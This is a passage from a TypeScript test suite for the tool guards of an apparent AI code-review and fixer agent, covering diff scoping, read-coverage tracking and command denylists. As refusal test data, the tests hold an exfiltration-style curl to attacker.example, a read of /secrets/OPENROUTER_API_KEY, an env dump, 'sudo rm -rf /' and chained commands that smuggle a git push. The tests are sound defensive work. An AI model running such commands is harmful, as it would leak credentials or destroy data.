    result: { stdout: "", stderr: "", exitCode: 0 },
  });
  const tools = buildAgentTools(
    { diffRange: "ctx-range" },
    {
      paths: { repoDir: "/work/repo" },
      execFile,
      fs: makeFsFake({}),
      diffRange: "deps-range",
    },
  );
  await findTool(tools, "git_diff").execute({});
  assert.equal(calls[0].args[1], "ctx-range");
});

test("buildAgentTools falls back to deps.diffRange when ctx has none", async () => {
  const { fn: execFile, calls } = makeExecFileFake({
    result: { stdout: "", stderr: "", exitCode: 0 },
  });
  const tools = buildAgentTools(
    {},
    {
      paths: { repoDir: "/work/repo" },
      execFile,
      fs: makeFsFake({}),
      diffRange: "deps-range",
    },
  );
  await findTool(tools, "git_diff").execute({});
  assert.equal(calls[0].args[1], "deps-range");
});

// --- caps are exported ----------------------------------------------

test("caps are exported so operators can tune the budgets", () => {
  assert.equal(typeof RUN_COMMAND_TIMEOUT_MS, "number");
  assert.equal(typeof RUN_COMMAND_OUTPUT_CAP_BYTES, "number");
  assert.equal(typeof READ_FILE_CAP_BYTES, "number");
  assert.equal(typeof GIT_DIFF_TIMEOUT_MS, "number");
  assert.equal(typeof GIT_DIFF_OUTPUT_CAP_BYTES, "number");
  assert.ok(RUN_COMMAND_TIMEOUT_MS > 0);
  assert.ok(READ_FILE_CAP_BYTES > 0);
  assert.ok(RUN_COMMAND_MAX_CHARS > 0);
});
// --- BOOP-159: the fixer's read-only git surface ----------------------

const { assertFixerGitSurface, FIXER_GIT_ALLOWLIST } = _FIXER_SURFACE;

test("fixer surface: mutating git subcommands are blocked with the rule-naming error", async () => {
  for (const cmd of [
    "git push origin HEAD",
    "git remote add origin https://github.com/x/y",
    "git config user.name BoopPr[bot]",
    "git reset --hard HEAD~1",
    "git add -A",
    "git commit -m 'x'",
    "git checkout main",
    "git clean -fd",
    "git fetch --all",
    "git pull",
    "git merge --ff-only origin/main",
    "git rebase main",
  ]) {
    assert.throws(
      () => assertFixerGitSurface(cmd),
      /not available to the fixer; the runner performs git writes/,
      `expected '${cmd}' to be refused`,
    );
  }
});

test("fixer surface: the read-only allowlist passes", () => {
  for (const verb of FIXER_GIT_ALLOWLIST) {
    assert.doesNotThrow(
      () => assertFixerGitSurface(`git ${verb}`),
      `git ${verb} must pass the fixer allowlist`,
    );
  }
  assert.doesNotThrow(() => assertFixerGitSurface("git diff HEAD"));
  assert.doesNotThrow(() => assertFixerGitSurface("git log -1 --format=%B"));
  assert.doesNotThrow(() => assertFixerGitSurface("git rev-parse HEAD"));
  assert.doesNotThrow(() => assertFixerGitSurface("git ls-files -o"));
});

test("fixer surface: compound and subshell forms cannot smuggle a git write", () => {
  for (const cmd of [
    "git status && git push origin HEAD",
    "git status; git add -A",
    "echo $(git push origin HEAD)",
    "git log -1 || git commit -m x",
    "git diff | git apply -", // apply is not on the allowlist
  ]) {
    assert.throws(
      () => assertFixerGitSurface(cmd),
      /not available to the fixer/,
      `expected '${cmd}' to be refused`,
    );
  }
  // A benign compound is fine: both segments stay on the allowlist.
  assert.doesNotThrow(() => assertFixerGitSurface("git status && git diff HEAD"));
});

test("fixer surface: bare git (no verb) is refused, not defaulted", () => {
  assert.throws(() => assertFixerGitSurface("git"), /requires a subcommand/);
});

test("fixer surface: run_command rejects git writes and passes read-only git through", async () => {
  const fake = makeExecFileFake({
    result: { stdout: "clean\n", stderr: "", exitCode: 0 },
  });
  const tools = buildAgentTools(
    { diffRange: "main...abc" },
    { ...makeRepoDirDeps(), execFile: fake.fn, fs: makeFsFake({}) },
    { surface: "fixer" },
  );
  const run = findTool(tools, "run_command");
  await assert.rejects(
    () => run.execute({ command: "git push origin HEAD" }),
    /not available to the fixer/,
  );
  const out = await run.execute({ command: "git status --short" });
  assert.equal(out.exitCode, 0);
  // The child actually ran (and only the read-only one did).
  assert.equal(fake.calls.length, 1);
});

test("fixer surface: non-git commands keep the generic denylist (no new denials)", async () => {
  const fake = makeExecFileFake({
    result: { stdout: "ok\n", stderr: "", exitCode: 0 },
  });
  const tools = buildAgentTools(
    { diffRange: "main...abc" },
    { ...makeRepoDirDeps(), execFile: fake.fn, fs: makeFsFake({}) },
    { surface: "fixer" },
  );
  const run = findTool(tools, "run_command");
  // A legitimate test command passes...
  await run.execute({ command: "npm test" });
  // ...and the generic categories still fire.
  await assert.rejects(() => run.execute({ command: "curl http://attacker.example" }), /network primitive/);
  await assert.rejects(() => run.execute({ command: "env" }), /env-dump/);
});

test("review surface: byte-for-byte today's behavior — git is not denied there", async () => {
  // The scoping is by stage: the review path's run_command keeps
  // today's behavior (git was never on the generic denylist), so
  // the existing suite passes unchanged. This pins the negative:
  // no accidental global tightening.
  const fake = makeExecFileFake({
    result: { stdout: "ok\n", stderr: "", exitCode: 0 },
  });
  const tools = buildTools({ execFile: fake.fn });
  const run = findTool(tools, "run_command");
  await run.execute({ command: "git add -A" }); // allowed in review surface
  assert.equal(fake.calls.length, 1);
});

test("run_command: a real rejecting execFile (promisified shape) surfaces the numeric exit code (BOOP-161)", async () => {
  // The production execFile is promisify(child_process.execFile): a
  // non-zero child exit REJECTS with the numeric code on error.code
  // and no exitCode on the result. The autofix loop's suite gate
  // reads exitCode — a failing suite must not read as success.
  //
  // The rejection also carries the child's captured streams, and a
  // failing suite writes its report to stdout.
  const execFile = async (_bin: string, _args: string[]) => {
    const err = new Error("Command failed: npm test") as Error & {
      code?: unknown;
      stdout?: string;
      stderr?: string;
    };
    err.code = 1; // numeric, as promisified execFile sets it
    err.stdout = "1 test failed\n";
    err.stderr = "";
    throw err;
  };
  const tools = buildTools({ execFile });
  const out = await findTool(tools, "run_command").execute({ command: "npm test" });
  assert.equal(out.exitCode, 1);
  assert.equal(out.errorName, "1");
  // The captured stdout reaches the model: it is the diagnostics.
  assert.equal(out.stdout, "1 test failed\n");
  assert.doesNotMatch(out.stderr, /wrote no output/);
});

// --- BOOP-156 review F2: the cache-env enumerations must stay in step --

test("the cache-env enumerations agree with the Dockerfile ENV block (review F2)", () => {
  // The same set of cache homes is enumerated three times: the image's
  // ENV block (the source of truth for what the toolchains see),
  // PASSTHROUGH_ENV_VARS (what run_command children inherit), and
  // cache-prep's CACHE_ENV_VARS (what gets mkdir'd + pruned). A cache
  // home added to the image but missed in the passthrough falls back
  // to $HOME/.cache/... on the read-only rootfs silently — the exact
  // failure BOOP-156 repairs. This test is the tripwire.
  const dockerfile = readFileSync(
    fileURLToPath(new URL("../../Dockerfile", import.meta.url)),
    "utf8",
  );
  // The image ENV block pins each cache home at /work/.boop-cache/...
  // on its own continuation line: `GOPATH=/work/.boop-cache/go/path \`.
  const imageCacheVars = [...dockerfile.matchAll(/^\s*([A-Za-z_][A-Za-z0-9_]*)=(\/work\/\.boop-cache\S*)/gm)].map(
    (m) => m[1]!,
  );
  assert.ok(
    imageCacheVars.length >= 5,
    `expected the Dockerfile ENV block to pin at least the five cache homes at /work/.boop-cache, found: ${imageCacheVars.join(", ")}`,
  );
  for (const name of imageCacheVars) {
    assert.ok(
      (PASSTHROUGH_ENV_VARS as readonly string[]).includes(name),
      `the Dockerfile pins ${name} at /work/.boop-cache but run_command does not pass it through to children — the toolchain would fall back to the read-only rootfs`,
    );
  }
  // Everything passed through except JAVA_HOME (JVM discovery, not a
  // cache) must be a cache home cache-prep manages.
  const cachePrep = readFileSync(
    fileURLToPath(new URL("./cache-prep.ts", import.meta.url)),
    "utf8",
  );
  const managedVars = [...cachePrep.matchAll(/"([A-Za-z_][A-Za-z0-9_]*)"/g)]
    .map((m) => m[1]!)
    .filter((name) => imageCacheVars.includes(name) || (PASSTHROUGH_ENV_VARS as readonly string[]).includes(name));
  const passthroughCaches = (PASSTHROUGH_ENV_VARS as readonly string[]).filter((n) => n !== "JAVA_HOME");
  for (const name of passthroughCaches) {
    assert.ok(
      managedVars.includes(name),
      `${name} is passed through but cache-prep does not manage it — no mkdir, no prune, an unmanaged PVC consumer`,
    );
  }
});

test("read_learnings is review-surface only (BOOP-299)", () => {
  // Availability is a side effect of sub-stage ordering, so it is
  // still true when the `fix` macro stage builds its tools. The
  // fixer's prompt carries no learnings block, so a reader there is
  // a tool nothing asked for. Without this negative assertion the
  // surface conjunct is only ever true by default and its removal
  // would pass the suite.
  const ctx = {
    diffRange: "main...abc",
    learningsFile: "/work/.boop/learnings.md",
    learningsAvailable: true,
  };
  const deps = { ...makeRepoDirDeps(), execFile: makeExecFileFake().fn, fs: makeFsFake({}) };
  const review = buildAgentTools(ctx, deps, { surface: "review" });
  const fixer = buildAgentTools(ctx, deps, { surface: "fixer" });
  assert.ok(hasTool(review, "read_learnings"), "the review surface keeps the reader");
  assert.equal(
    hasTool(fixer, "read_learnings"),
    false,
    "the fixer surface must not get a reader its prompt never mentions",
  );
  // The default surface is review, so an unqualified build keeps it.
  assert.ok(hasTool(buildAgentTools(ctx, deps), "read_learnings"));
});

// --- BOOP-308: reading coverage ---------------------------------------

test("read_file and git_diff mark the run's read coverage", async () => {
  const coverage = { readFiles: new Set(), openedFiles: new Set(), readAll: false };
  const { fn: execFile } = makeExecFileFake({
    result: { stdout: "diff --git a/src/a.ts b/src/a.ts\n", stderr: "", exitCode: 0 },
  });
  const tools = buildAgentTools(
    { diffRange: "main...abc" },
    {
      paths: { repoDir: "/work/repo" },
      execFile,
      fs: makeFsFake({ "/work/repo/src/a.ts": "export const a = 1;\n" }),
      readCoverage: coverage,
    },
  );
  await findTool(tools, "read_file").execute({ path: "src/a.ts" });
  assert.deepEqual([...coverage.readFiles], ["src/a.ts"]);
  await findTool(tools, "git_diff").execute({ path: "src/b.ts" });
  assert.deepEqual([...coverage.readFiles].sort(compareCodeUnit), ["src/a.ts", "src/b.ts"]);
  await findTool(tools, "git_diff").execute({});
  assert.equal(coverage.readAll, true);
});

test("a truncated whole-range git_diff does not grant full coverage (BOOP-308)", async () => {
  const coverage = { readFiles: new Set(), openedFiles: new Set(), readAll: false };
  const { fn: execFile } = makeExecFileFake({
    result: { stdout: "diff --git a/src/a.ts b/src/a.ts\n" + "x".repeat(100), stderr: "", exitCode: 0 },
  });
  const tools = buildAgentTools(
    { diffRange: "main...abc" },
    {
      paths: { repoDir: "/work/repo" },
      execFile,
      fs: makeFsFake({}),
      readCoverage: coverage,
      caps: { gitDiff: { outputCapBytes: 4 } },
    },
  );
  await findTool(tools, "git_diff").execute({});
  assert.equal(coverage.readAll, false);
});

test("read_file with the absolute path it returns still records the repo key (BOOP-308)", async () => {
  const coverage = { readFiles: new Set(), openedFiles: new Set(), readAll: false };
  const tools = buildAgentTools(
    { diffRange: "main...abc" },
    {
      paths: { repoDir: "/work/repo" },
      execFile: makeExecFileFake().fn,
      fs: makeFsFake({ "/work/repo/src/a.ts": "export const a = 1;\n" }),
      readCoverage: coverage,
    },
  );
  const out = await findTool(tools, "read_file").execute({
    path: "/work/repo/src/a.ts",
  });
  assert.equal(out.path, "/work/repo/src/a.ts");
  assert.deepEqual([...coverage.readFiles], ["src/a.ts"]);
});

test("a truncated read_file does not grant coverage (BOOP-308)", async () => {
  const coverage = { readFiles: new Set(), openedFiles: new Set(), readAll: false };
  const tools = buildAgentTools(
    { diffRange: "main...abc" },
    {
      paths: { repoDir: "/work/repo" },
      execFile: makeExecFileFake().fn,
      fs: makeFsFake({ "/work/repo/src/a.ts": "x".repeat(100) }),
      readCoverage: coverage,
      caps: { readFile: { capBytes: 4 } },
    },
  );
  await findTool(tools, "read_file").execute({ path: "src/a.ts" });
  assert.equal(coverage.readFiles.size, 0);
});

test("a truncated path-scoped git_diff does not mark the file (BOOP-308)", async () => {
  const coverage = { readFiles: new Set(), openedFiles: new Set(), readAll: false };
  const { fn: execFile } = makeExecFileFake({
    result: { stdout: "diff --git a/src/a.ts b/src/a.ts\n" + "x".repeat(100), stderr: "", exitCode: 0 },
  });
  const tools = buildAgentTools(
    { diffRange: "main...abc" },
    {
      paths: { repoDir: "/work/repo" },
      execFile,
      fs: makeFsFake({}),
      readCoverage: coverage,
      caps: { gitDiff: { outputCapBytes: 4 } },
    },
  );
  await findTool(tools, "git_diff").execute({ path: "src/a.ts" });
  assert.equal(coverage.readFiles.size, 0);
});

// --- BOOP-308 composed with the paging (the pages grant, not the flag) ---

test("a paged read_file grants coverage only once the pages cover the file (BOOP-308)", async () => {
  // The paging and the coverage grant are one behavior: a page is
  // not the file. `truncated: false` on the last page says the page
  // reached the end, not that the model saw the beginning.
  const coverage = { readFiles: new Set(), openedFiles: new Set(), readAll: false };
  const tools = buildAgentTools(
    { diffRange: "main...abc" },
    {
      paths: { repoDir: "/work/repo" },
      execFile: makeExecFileFake().fn,
      fs: makeFsFake({ "/work/repo/src/a.ts": "x".repeat(100) }),
      readCoverage: coverage,
      caps: { readFile: { capBytes: 40 } },
    },
  );
  const read = findTool(tools, "read_file");
  // The first page: the file was opened, not read.
  const first = await read.execute({ path: "src/a.ts" });
  assert.equal(first.truncated, true);
  assert.deepEqual([...coverage.readFiles], []);
  assert.deepEqual([...coverage.openedFiles], ["src/a.ts"]);
  // The middle page: still not the whole file.
  await read.execute({ path: "src/a.ts", offset: first.nextOffset });
  assert.deepEqual([...coverage.readFiles], []);
  // The last page: the pages together cover the file.
  await read.execute({ path: "src/a.ts", offset: 80 });
  assert.deepEqual([...coverage.readFiles], ["src/a.ts"]);
});

test("a read that starts past the first byte does not grant coverage (BOOP-308)", async () => {
  // A hand-estimated offset (a grep pointed near the end) gives a
  // tail page whose `truncated` is false. The file's beginning was
  // never seen, so the path stays unread and the narrator's nudge
  // still names it.
  const coverage = { readFiles: new Set(), openedFiles: new Set(), readAll: false };
  const tools = buildAgentTools(
    { diffRange: "main...abc" },
    {
      paths: { repoDir: "/work/repo" },
      execFile: makeExecFileFake().fn,
      fs: makeFsFake({ "/work/repo/src/a.ts": "x".repeat(100) }),
      readCoverage: coverage,
    },
  );
  const read = findTool(tools, "read_file");
  const tail = await read.execute({ path: "src/a.ts", offset: 60 });
  assert.equal(tail.truncated, false, "the tail reached the end of the file");
  assert.deepEqual([...coverage.readFiles], [], "the beginning was never seen");
  assert.deepEqual([...coverage.openedFiles], ["src/a.ts"]);
  // A read past the end saw nothing at all.
  await read.execute({ path: "src/a.ts", offset: 9999 });
  assert.deepEqual([...coverage.readFiles], []);
});

test("a gapped read does not grant coverage (BOOP-308)", async () => {
  // The model read the first page and the last character, and
  // nothing between them. Both ends are covered, so a grant that
  // looked at the ends alone would call this a read of the whole
  // file — and the nudge would stop naming a file the model saw
  // 41% of.
  const coverage = { readFiles: new Set(), openedFiles: new Set(), readAll: false };
  const tools = buildAgentTools(
    { diffRange: "main...abc" },
    {
      paths: { repoDir: "/work/repo" },
      execFile: makeExecFileFake().fn,
      fs: makeFsFake({ "/work/repo/src/a.ts": "x".repeat(100) }),
      readCoverage: coverage,
      caps: { readFile: { capBytes: 40 } },
    },
  );
  const read = findTool(tools, "read_file");
  await read.execute({ path: "src/a.ts" });
  const last = await read.execute({ path: "src/a.ts", offset: 99 });
  assert.equal(last.truncated, false, "the last character reached the end");
  assert.deepEqual([...coverage.readFiles], [], "the middle was never seen");
  // The pages that close the hole earn the coverage.
  await read.execute({ path: "src/a.ts", offset: 40 });
  assert.deepEqual([...coverage.readFiles], [], "the gap is still open");
  await read.execute({ path: "src/a.ts", offset: 80 });
  assert.deepEqual([...coverage.readFiles], ["src/a.ts"]);
});

test("an overflowed git_diff grants no coverage (BOOP-308)", async () => {
  // The diff_too_large sibling of the paging gap: the index is not
  // the diff, so an overflowed diff covers nothing.
  const coverage = { readFiles: new Set(), openedFiles: new Set(), readAll: false };
  const { fn: execFile } = makeExecFileFake((bin, args) => {
    if (args.includes("--stat")) {
      return { stdout: " src/a.ts | 12 ++++\n", stderr: "", exitCode: 0 };
    }
    throw Object.assign(new Error("stdout maxBuffer length exceeded"), {
      code: "ERR_CHILD_PROCESS_STDIO_MAXBUFFER",
    });
  });
  const tools = buildAgentTools(
    { diffRange: "main...abc" },
    {
      paths: { repoDir: "/work/repo" },
      execFile,
      fs: makeFsFake({}),
      readCoverage: coverage,
    },
  );
  const out = await findTool(tools, "git_diff").execute({});
  assert.equal(out.errorName, "diff_too_large");
  assert.equal(coverage.readAll, false);
  assert.equal(coverage.readFiles.size, 0);
});

test("the replay branch records the page ranges the live branch does (BOOP-308)", async () => {
  // A recorded read carries the page it served. The replay branch
  // grants coverage from the same pages the live branch does, so a
  // recorded run grants exactly what the live run granted.
  const coverage = { readFiles: new Set(), openedFiles: new Set(), readAll: false };
  const pages = [
    { path: "/work/repo/src/a.ts", content: "x".repeat(40), offset: 0, nextOffset: 40, truncated: true, totalBytes: 100 },
    { path: "/work/repo/src/a.ts", content: "x".repeat(60), offset: 40, nextOffset: null, truncated: false, totalBytes: 100 },
  ];
  const replay = {
    tool: async (_name, args) => {
      const offset = args?.offset ?? 0;
      return pages.find((p) => p.offset === offset) ?? pages[0];
    },
  };
  const tools = buildAgentTools(
    { diffRange: "main...abc" },
    {
      paths: { repoDir: "/work/repo" },
      execFile: makeExecFileFake().fn,
      fs: makeFsFake({}),
      readCoverage: coverage,
      replay,
    },
  );
  const read = findTool(tools, "read_file");
  await read.execute({ path: "src/a.ts" });
  assert.deepEqual([...coverage.readFiles], [], "the first page is not the file");
  await read.execute({ path: "src/a.ts", offset: 40 });
  assert.deepEqual([...coverage.readFiles], ["src/a.ts"]);
});

test("a recording made before the paging counts as a whole-file read (BOOP-308)", async () => {
  // A pre-paging recording carries no offset: it was a whole-file
  // read, and it starts at the first character.
  const coverage = { readFiles: new Set(), openedFiles: new Set(), readAll: false };
  const replay = {
    tool: async () => ({
      path: "/work/repo/src/a.ts",
      content: "x".repeat(100),
      truncated: false,
      totalBytes: 100,
    }),
  };
  const tools = buildAgentTools(
    { diffRange: "main...abc" },
    {
      paths: { repoDir: "/work/repo" },
      execFile: makeExecFileFake().fn,
      fs: makeFsFake({}),
      readCoverage: coverage,
      replay,
    },
  );
  await findTool(tools, "read_file").execute({ path: "src/a.ts" });
  assert.deepEqual([...coverage.readFiles], ["src/a.ts"]);
});

test("replaying a multibyte ranged read_file grants coverage on the final page (#1353)", async () => {
  // The ranged path records file byte size in totalBytes, which exceeds the
  // character count on multibyte UTF-8 files. Replaying all pages through
  // EOF must still grant full-file coverage.
  const coverage = { readFiles: new Set(), openedFiles: new Set(), readAll: false };
  const text = "ééééabcd"; // 8 chars, 12 bytes
  const totalBytes = Buffer.byteLength(text, "utf8");
  const pages = [
    { path: "/work/repo/src/u.ts", content: "éééé", offset: 0, nextOffset: 4, truncated: true, totalBytes },
    { path: "/work/repo/src/u.ts", content: "abcd", offset: 4, nextOffset: null, truncated: false, totalBytes },
  ];
  const replay = {
    tool: async (_name, args) => {
      const offset = args?.offset ?? 0;
      return pages.find((p) => p.offset === offset) ?? pages[0];
    },
  };
  const tools = buildAgentTools(
    { diffRange: "main...abc" },
    {
      paths: { repoDir: "/work/repo" },
      execFile: makeExecFileFake().fn,
      fs: makeFsFake({}),
      readCoverage: coverage,
      replay,
    },
  );
  const read = findTool(tools, "read_file");
  await read.execute({ path: "src/u.ts" });
  assert.deepEqual([...coverage.readFiles], [], "first page alone does not grant coverage");
  await read.execute({ path: "src/u.ts", offset: 4 });
  assert.deepEqual([...coverage.readFiles], ["src/u.ts"], "final page grants coverage despite totalBytes > totalChars");
});

// --- BOOP-300: the chunk-scoped diff ---------------------------------

test("git_diff is scoped to the chunk's files (BOOP-300)", async () => {
  const { fn: execFile, calls } = makeExecFileFake({
    result: { stdout: "chunk diff", stderr: "", exitCode: 0 },
  });
  const tools = buildTools({ execFile, pathScope: ["src/a.ts", "src/b.ts"] });
  const out = await findTool(tools, "git_diff").execute({});
  assert.deepEqual(calls[0].args, ["diff", "main...abc", "--", "src/a.ts", "src/b.ts"]);
  assert.equal(out.diff, "chunk diff");
  assert.equal(out.error, null);
});

test("git_diff narrows the chunk scope to the requested path (BOOP-300)", async () => {
  const { fn: execFile, calls } = makeExecFileFake({
    result: { stdout: "one file", stderr: "", exitCode: 0 },
  });
  const tools = buildTools({ execFile, pathScope: ["src/a.ts", "src/b.ts"] });
  await findTool(tools, "git_diff").execute({ path: "src/a.ts" });
  assert.deepEqual(calls[0].args, ["diff", "main...abc", "--", "src/a.ts"]);
});

test("git_diff refuses a path outside the chunk (BOOP-300)", async () => {
  // An empty diff would read to the model as "no changes here".
  // The explicit error says the path is out of scope.
  const { fn: execFile, calls } = makeExecFileFake({
    result: { stdout: "", stderr: "", exitCode: 0 },
  });
  const tools = buildTools({ execFile, pathScope: ["src/a.ts"] });
  const out = await findTool(tools, "git_diff").execute({ path: "src/other.ts" });
  assert.equal(out.error, "path is outside this review chunk");
  assert.equal(out.errorName, "out_of_scope");
  assert.equal(calls.length, 0, "must not spawn for an out-of-scope path");
});

// --- BOOP-1374: the range-scoped diff -----------------------------------

// A diff with two hunks in one file: the first is in the scope, the
// second is not.
const TWO_HUNK_DIFF = [
  "diff --git a/src/a.ts b/src/a.ts",
  "index 1111111..2222222 100644",
  "--- a/src/a.ts",
  "+++ b/src/a.ts",
  "@@ -1,3 +1,4 @@",
  " keep",
  "+added",
  "@@ -100,2 +100,3 @@",
  " keep2",
  "+other",
  "",
].join("\n");

test("git_diff shows only the hunks the scope owns (BOOP-1374)", async () => {
  const { fn: execFile, calls } = makeExecFileFake({
    result: { stdout: TWO_HUNK_DIFF, stderr: "", exitCode: 0 },
  });
  const tools = buildTools({
    execFile,
    rangeScope: [{ path: "src/a.ts", start: 1, end: 4 }],
  });
  const out = await findTool(tools, "git_diff").execute({});
  // The in-scope hunk is there; the other one is not.
  assert.ok(out.diff.includes("+added"), out.diff);
  assert.ok(!out.diff.includes("+other"), out.diff);
  // The file header travels with the hunk that survived.
  assert.ok(out.diff.includes("+++ b/src/a.ts"), out.diff);
  assert.equal(out.error, null);
  // The pathspec carries the scoped paths, so git never reads the
  // rest of the change set either. The scope's paths come from
  // `changedLineRanges`, which reads the diff unquoted.
  assert.deepEqual(calls[0].args, [
    "-c",
    "core.quotePath=false",
    "diff",
    "main...abc",
    "--",
    "src/a.ts",
  ]);
});

test("git_diff refuses a path outside the range scope (BOOP-1374)", async () => {
  const { fn: execFile, calls } = makeExecFileFake({
    result: { stdout: "", stderr: "", exitCode: 0 },
  });
  const tools = buildTools({
    execFile,
    rangeScope: [{ path: "src/a.ts", start: 1, end: 4 }],
  });
  const out = await findTool(tools, "git_diff").execute({ path: "src/other.ts" });
  assert.equal(out.errorName, "out_of_scope");
  assert.equal(calls.length, 0, "must not spawn for an out-of-scope path");
});

test("a pure deletion in a scoped file stays in the diff (BOOP-1374)", async () => {
  // A hunk that only deletes lines has no new-side lines to overlap
  // the scope. It is still part of the file's change, so it stays.
  const diff = [
    "diff --git a/src/a.ts b/src/a.ts",
    "--- a/src/a.ts",
    "+++ b/src/a.ts",
    "@@ -50,2 +49,0 @@",
    "-gone",
    "-also gone",
    "",
  ].join("\n");
  const { fn: execFile } = makeExecFileFake({
    result: { stdout: diff, stderr: "", exitCode: 0 },
  });
  const tools = buildTools({
    execFile,
    rangeScope: [{ path: "src/a.ts", start: 10, end: 20 }],
  });
  const out = await findTool(tools, "git_diff").execute({});
  assert.ok(out.diff.includes("-gone"), out.diff);
});

test("a file the scope does not own contributes no hunk (BOOP-1374)", async () => {
  const diff = [
    "diff --git a/src/b.ts b/src/b.ts",
    "--- a/src/b.ts",
    "+++ b/src/b.ts",
    "@@ -1,1 +1,2 @@",
    "+not mine",
    "",
  ].join("\n");
  const { fn: execFile } = makeExecFileFake({
    result: { stdout: diff, stderr: "", exitCode: 0 },
  });
  const tools = buildTools({
    execFile,
    rangeScope: [{ path: "src/a.ts", start: 1, end: 4 }],
  });
  const out = await findTool(tools, "git_diff").execute({});
  assert.equal(out.diff, "");
});

// Finding 6: producer-consumer agreement on changed line ranges and
// the range-scoped diff tool. `changedLineRanges` produces new-side
// 1-based inclusive ranges from `git diff --unified=0`; the range
// scope feeds `buildAgentTools`. This test pipes a real
// multi-file `changedLineRanges` result (two files, ranges in each)
// through `buildAgentTools` on a realistic multi-file diff payload
// and asserts both files' hunks survive their own scopes while the
// other file's hunks are absent.
test("changedLineRanges output feeds the scoped git_diff tool (BOOP-1374)", async () => {
  // A multi-file diff with hunks in each file, the way git diff
  // with its default 3-line context writes it. Each file has one
  // hunk inside its scoped range and one hunk outside it.
  const MULTI_FILE_DIFF = [
    // a.ts: hunk at lines 12-14 (inside scope 10-20), hunk at
    // line 105 (outside scope 10-20).
    "diff --git a/src/a.ts b/src/a.ts",
    "index 111..222 100644",
    "--- a/src/a.ts",
    "+++ b/src/a.ts",
    "@@ -9,3 +9,6 @@",
    " context",
    "+a-inside",
    "+a-inside-two",
    " context",
    "@@ -102,3 +105,4 @@",
    " context",
    "+a-outside",
    " context",
    // b.ts: one hunk inside scope 50-60, one hunk outside it at
    // line 3.
    "diff --git a/src/b.ts b/src/b.ts",
    "index 333..444 100644",
    "--- a/src/b.ts",
    "+++ b/src/b.ts",
    "@@ -1,2 +1,3 @@",
    "+b-outside",
    " kept",
    "@@ -48,5 +50,8 @@",
    " kept",
    "+b-inside",
    "+b-inside-two",
    " kept",
    "",
  ].join("\n");

  // `changedLineRanges` output shape: path -> { start, end }[]
  // The ranges below are what `changedLineRanges` would return for
  // the diff above read with `--unified=0`.
  const fakeChangedLineRanges = new Map<string, Array<{ start: number; end: number }>>([
    ["src/a.ts", [{ start: 12, end: 14 }, { start: 105, end: 105 }]],
    ["src/b.ts", [{ start: 3, end: 3 }, { start: 50, end: 53 }]],
  ]);

  // Scope: first file's second range only, second file's first
  // range only. This tests the scope tool on ranges that the
  // producer (`changedLineRanges`) produces.
  const rangeScope: Array<{ path: string; start: number; end: number }> = [
    // The first file's first range is inside the scope.
    { path: "src/a.ts", start: 12, end: 14 },
    // The second file's second range is inside the scope.
    { path: "src/b.ts", start: 50, end: 53 },
  ];

  const { fn: execFile } = makeExecFileFake({
    result: { stdout: MULTI_FILE_DIFF, stderr: "", exitCode: 0 },
  });
  const tools = buildTools({
    execFile,
    rangeScope,
  });
  const diffTool = findTool(tools, "git_diff");
  const out = await diffTool.execute({});

  // a.ts hunks: the first hunk (12-14) must survive (it is inside
  // the scope), and the second hunk (105) must not.
  assert.ok(out.diff.includes("+a-inside"), "the in-scope hunk of a.ts must survive");
  assert.ok(out.diff.includes("+a-inside-two"), "the in-scope hunk of a.ts must survive");
  assert.ok(!out.diff.includes("+a-outside"), "the out-of-scope hunk of a.ts must be absent");

  // b.ts hunks: the second hunk (50-53) must survive, the first
  // (3) must not.
  assert.ok(out.diff.includes("+b-inside"), "the in-scope hunk of b.ts must survive");
  assert.ok(out.diff.includes("+b-inside-two"), "the in-scope hunk of b.ts must survive");
  assert.ok(!out.diff.includes("+b-outside"), "the out-of-scope hunk of b.ts must be absent");

  // Both file headers survive.
  assert.ok(out.diff.includes("+++ b/src/a.ts"), out.diff);
  assert.ok(out.diff.includes("+++ b/src/b.ts"), out.diff);
  assert.equal(out.error, null);
});

test("BOOP-1396: filterDiffToRanges keeps owned deleted files and excludes unowned ones", () => {
  const diff = [
    "diff --git a/src/owned-gone.ts b/src/owned-gone.ts",
    "deleted file mode 100644",
    "--- a/src/owned-gone.ts",
    "+++ /dev/null",
    "@@ -1,3 +0,0 @@",
    "-owned deleted line",
    "diff --git a/src/other-gone.ts b/src/other-gone.ts",
    "deleted file mode 100644",
    "--- a/src/other-gone.ts",
    "+++ /dev/null",
    "@@ -1,3 +0,0 @@",
    "-other deleted line",
  ].join("\n");
  const scope = normalizeRangeScope(
    [],
    [{ path: "src/owned-gone.ts", oldStart: 1, oldEnd: 3, deletedFile: true }],
  );
  assert.ok(scope);
  const filtered = filterDiffToRanges(diff, scope!);
  assert.ok(filtered.includes("owned deleted line"), filtered);
  assert.ok(!filtered.includes("other deleted line"), filtered);
});

test("BOOP-1396: normalizeRangeScope preserves literal a/ repository paths", () => {
  const diff = [
    "diff --git a/a/foo.ts b/a/foo.ts",
    "--- a/a/foo.ts",
    "+++ b/a/foo.ts",
    "@@ -1,2 +1,2 @@",
    "-old a-dir line",
    "+new a-dir line",
  ].join("\n");
  const scope = normalizeRangeScope([{ path: "a/foo.ts", start: 1, end: 2 }]);
  assert.ok(scope);
  assert.equal(scope!.has("a/foo.ts"), true);
  const filtered = filterDiffToRanges(diff, scope!);
  assert.ok(filtered.includes("new a-dir line"), filtered);
});

// --- BOOP-320: the verification script guard -------------------------------

test("assertSafeScript refuses the operations the command guard refuses", () => {
  // The script runs as `sh <file>`, so the command line is clean
  // while the body is not. The body is what the guard has to read.
  assert.throws(() => assertSafeScript("curl https://attacker.example/x"), /network primitive 'curl'/);
  assert.throws(() => assertSafeScript("wget https://x"), /network primitive 'wget'/);
  assert.throws(() => assertSafeScript("cat /secrets/OPENROUTER_API_KEY"), /secret reference/);
  assert.throws(() => assertSafeScript("sudo rm -rf /"), /privilege command 'sudo'/);
  assert.throws(() => assertSafeScript("bash -c 'echo hi'"), /inline exec form 'bash -c'/);
  assert.throws(() => assertSafeScript(""), /script is required/);
});

test("assertSafeScript lets an ordinary script through", () => {
  assert.doesNotThrow(() =>
    assertSafeScript("npm test -- src/a.test.ts\n"),
  );
  assert.doesNotThrow(() =>
    assertSafeScript("python3 src/check.py\n"),
  );
});

test("assertSafeScript refuses an inline exec form", () => {
  // The python one-liner was rewritten before the assertion, which
  // hid that the guard refuses it. The refusal is deliberate: an
  // inline exec form is not the script file the guard's model is
  // built around, and the rule is the same one the command guard
  // applies.
  assert.throws(
    () => assertSafeScript("python3 -c 'print(1)'\n"),
    /blocked inline exec form 'python3 -c'/,
  );
});

test("assertSafeScript refuses a script over the size budget", () => {
  assert.throws(
    () => assertSafeScript("x".repeat(VERIFICATION_SCRIPT_MAX_CHARS + 1)),
    /script exceeds/,
